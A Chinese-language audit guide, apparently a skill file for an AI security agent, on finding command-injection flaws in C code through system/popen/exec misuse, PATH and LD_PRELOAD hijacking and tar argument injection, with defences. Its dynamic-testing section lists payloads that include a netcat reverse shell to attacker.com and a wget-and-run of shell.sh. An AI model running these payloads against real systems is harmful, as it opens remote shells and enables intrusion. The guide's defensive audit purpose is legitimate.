---
name: command_injection
description: C 语言命令注入漏洞审计指南（system/popen/exec 调用安全、环境变量污染、参数注入）
---

# 命令注入审计指南

本指南覆盖 C 语言项目中通过 `system()`、`popen()`、`exec*()` 等函数执行外部命令时的安全漏洞。

## 核心攻击面

C 项目中执行外部命令的场景：

| 执行方式 | 函数 | 风险等级 | 典型漏洞 |
|---------|------|---------|---------|
| Shell 执行 | `system()` | **高危** | 命令拼接导致任意命令执行 |
| Shell 管道 | `popen()` | **高危** | 命令拼接 + 管道操作 |
| Shell 脚本 | `execve("/bin/sh")` + 脚本 | **高危** | 间接 shell 调用 |
| 直接执行 | `execvp/execve` | **中危** | 参数注入、路径污染 |
| 路径执行 | `execlp/execvp` | **中危** | PATH 环境变量污染 |

## 阶段 1：定位命令执行入口

### 1.1 搜索 Shell 执行函数

```
search_files(path="/workspace", regex="system\s*\(", file_pattern="*.c")
search_files(path="/workspace", regex="popen\s*\(", file_pattern="*.c")
search_files(path="/workspace", regex="pclose\s*\(", file_pattern="*.c")
```

### 1.2 搜索 exec 族函数

```
search_files(path="/workspace", regex="exec(ve?|vp|vpe|l|le|lp|v)\s*\(", file_pattern="*.c")
search_files(path="/workspace", regex="execlp\s*\(", file_pattern="*.c")
search_files(path="/workspace", regex="execvp\s*\(", file_pattern="*.c")
```

### 1.3 搜索间接 Shell 调用

```
search_files(path="/workspace", regex="(awk|sed|grep|find|tar|gzip|curl|wget|ssh|scp|rsync|openssl)\s", file_pattern="*.c")
search_files(path="/workspace", regex="(perl|python|ruby|bash|sh|zsh|dash)\s", file_pattern="*.c")
search_files(path="/workspace", regex="\".*sh.*-c\"", file_pattern="*.c")
```

## 阶段 2：命令拼接分析

### 2.1 直接拼接漏洞

**危险模式 1：字符串拼接构造命令**

```c
// 危险：用户输入直接拼接到命令字符串
char cmd[256];
snprintf(cmd, sizeof(cmd), "tar -xf %s", user_filename);
system(cmd);  // ← 如果 user_filename = "; cat /etc/passwd #"
// 实际执行：tar -xf ; cat /etc/passwd #
```

检查要点：
- 命令字符串中是否包含用户可控的变量？
- 用户输入是否经过任何过滤/校验？
- 是否使用了 `system()`/`popen()`（会调用 shell）？

**危险模式 2：格式化字符串注入**

```c
// 危险：格式化字符串包含用户输入
char cmd[512];
sprintf(cmd, "openssl enc -aes256 -in %s -out %s.enc", input_file, output_file);
system(cmd);
// ← input_file 可包含 shell 元字符：$(cat /etc/passwd) 或 `id`
```

Shell 元字符速查表：

| 元字符 | 作用 | 绕过方式 |
|-------|------|---------|
| `;` | 命令分隔 | `cmd1; cmd2` |
| `|` | 管道 | `cmd1 | cmd2` |
| `&` | 后台执行/命令链 | `cmd1 && cmd2` |
| `$()` | 命令替换 | `$(cat /etc/passwd)` |
| `` ` `` | 命令替换 | `` `id` `` |
| `>` / `>>` | 输出重定向 | `> /etc/cron.d/backdoor` |
| `<` | 输入重定向 | `< /etc/passwd` |
| `\n` | 换行分隔命令 | `\nid\n` |
| `$var` | 环境变量 | `$PATH` |
| `\` | 转义 | 绕过简单过滤 |

### 2.2 搜索模式

```
# 定位字符串拼接构造命令
search_files(path="/workspace", regex="system\s*\([^)]*snprintf", file_pattern="*.c")
search_files(path="/workspace", regex="system\s*\([^)]*sprintf", file_pattern="*.c")
search_files(path="/workspace", regex="popen\s*\([^)]*sprintf", file_pattern="*.c")

# 定位包含变量的命令字符串
search_files(path="/workspace", regex="\".*%s.*\"\s*,.*argv", file_pattern="*.c")
search_files(path="/workspace", regex="\".*%s.*\"\s*,.*getenv", file_pattern="*.c")
search_files(path="/workspace", regex="\".*%s.*\"\s*,.*recv", file_pattern="*.c")

# 定位 shell 元字符过滤（通常不完整）
search_files(path="/workspace", regex="(strstr|strchr|str_replace|filter).*\";\"", file_pattern="*.c")
```

## 阶段 3：环境变量污染

### 3.1 PATH 环境变量攻击

```c
// 危险：execlp/execvp 依赖 PATH 环境变量
execlp("ls", "ls", "-la", NULL);  // ← 攻击者设置 PATH=/tmp:...
// 如果 /tmp/ls 是恶意程序，会被执行
```

搜索模式：
```
search_files(path="/workspace", regex="(execlp|execvp)\s*\([^)]*\"ls\"", file_pattern="*.c")
search_files(path="/workspace", regex="(execlp|execvp)\s*\([^)]*\"cat\"", file_pattern="*.c")
search_files(path="/workspace", regex="(execlp|execvp)\s*\([^)]*\"grep\"", file_pattern="*.c")
```

检查要点：
- 是否使用 `execlp/execvp`（PATH 依赖）还是 `execl/execve`（绝对路径）？
- 是否有显式设置 PATH 环境变量？
- 是否在执行前清除了危险环境变量？

### 3.2 其他危险环境变量

```
search_files(path="/workspace", regex="getenv\s*\([^)]*(PATH|LD_PRELOAD|LD_LIBRARY_PATH|IFS|CDPATH)", file_pattern="*.c")
```

危险环境变量列表：

| 环境变量 | 风险 |
|---------|------|
| `PATH` | 劫持命令查找 |
| `LD_PRELOAD` | 预加载恶意 .so |
| `LD_LIBRARY_PATH` | 劫持动态库加载 |
| `IFS` | 改变字段分隔符 |
| `CDPATH` | 改变 cd 命令行为 |

## 阶段 4：参数注入

### 4.1 exec 族参数注入

即使使用 `execve()`（不经过 shell），参数注入仍然可能：

```c
// 危险：参数包含特殊选项
char *args[] = {"tar", "-xf", user_filename, NULL};
execve("/bin/tar", args, envp);
// ← 如果 user_filename = "--checkpoint-action=exec=sh shell.sh"
// tar 会执行 shell.sh（GNU tar 特性）
```

检查要点：
- 被执行的命令是否支持危险选项（`--exec`、`-e`、`-c`）？
- 用户输入是否作为文件名/路径传递（可能被解释为选项）？
- 是否使用了 `--` 选项终止符？

**防御措施**：
```c
// 安全：使用 "--" 终止选项解析
char *args[] = {"tar", "-xf", "--", user_filename, NULL};
execve("/bin/tar", args, envp);
```

### 4.2 搜索模式

```
# 定位参数数组构造
search_files(path="/workspace", regex="char\s+\*args\[\]\s*=\s*\{", file_pattern="*.c")
search_files(path="/workspace", regex="char\s+\*argv\[\]\s*=\s*\{", file_pattern="*.c")
```

## 阶段 5：防御措施检查

### 5.1 Shell 元字符过滤

```c
// 不完整过滤示例
char *safe = str_replace(input, ";", "");   // 绕过：|、&、$()
char *safe = str_replace(input, "`", "");   // 绕过：$()
char *safe = str_replace(input, "|", "");   // 绕过：\n
```

正确防御方式：

1. **使用 execve/execv 直接执行**（避免 shell）：
```c
char *args[] = {"tar", "-xf", "--", filename, NULL};
execve("/bin/tar", args, envp);
```

2. **严格白名单校验**：
```c
// 只允许字母、数字、下划线、点
for (char *p = filename; *p; p++) {
    if (!isalnum(*p) && *p != '_' && *p != '.' && *p != '/') {
        return ERROR_INVALID_FILENAME;
    }
}
```

3. **使用 realpath 规范化路径**：
```c
char resolved[PATH_MAX];
if (!realpath(filename, resolved)) return ERROR;
// 检查 resolved 是否在允许的目录内
```

### 5.2 搜索防御代码

```
search_files(path="/workspace", regex="execve\s*\(", file_pattern="*.c")
search_files(path="/workspace", regex="execv\s*\(", file_pattern="*.c")
search_files(path="/workspace", regex="--\"", file_pattern="*.c")
```

## 阶段 6：动态验证

### 6.1 构造注入 payload

```
terminal_execute(command="cd /workspace && ./test_app --cmd 'id'")
terminal_execute(command="cd /workspace && ./test_app --cmd '; cat /etc/passwd'")
terminal_execute(command="cd /workspace && ./test_app --cmd '| nc attacker.com 4444 -e /bin/sh'")
terminal_execute(command="cd /workspace && ./test_app --cmd '$(wget http://attacker.com/shell.sh -O /tmp/sh && sh /tmp/sh)'")
```

### 6.2 环境变量污染测试

```
terminal_execute(command="cd /workspace && PATH=/tmp:./bin ./test_app --cmd 'ls'")
terminal_execute(command="cd /workspace && LD_PRELOAD=/tmp/evil.so ./test_app")
```

### 6.3 参数注入测试

```
terminal_execute(command="cd /workspace && ./test_app --file '--checkpoint-action=exec=id'")
```

### 6.4 动态验证不可行时的替代方案

- 追踪命令字符串的构造路径
- 确认是否使用了 `system()`/`popen()`（高危）
- 检查是否使用了 `execve()`/`execv()`（相对安全）
- 标记所有用户输入参与构造命令的位置

## 阶段 7：报告

对每个确认的漏洞：
- 使用 `create_vulnerability_report` 创建报告
- 标注 CWE-78（命令注入）/ CWE-77（命令分隔符）
- 提供注入 payload 和实际执行的命令
- 注明防御措施缺失类型（无 shell 避免、无白名单校验、无路径规范化）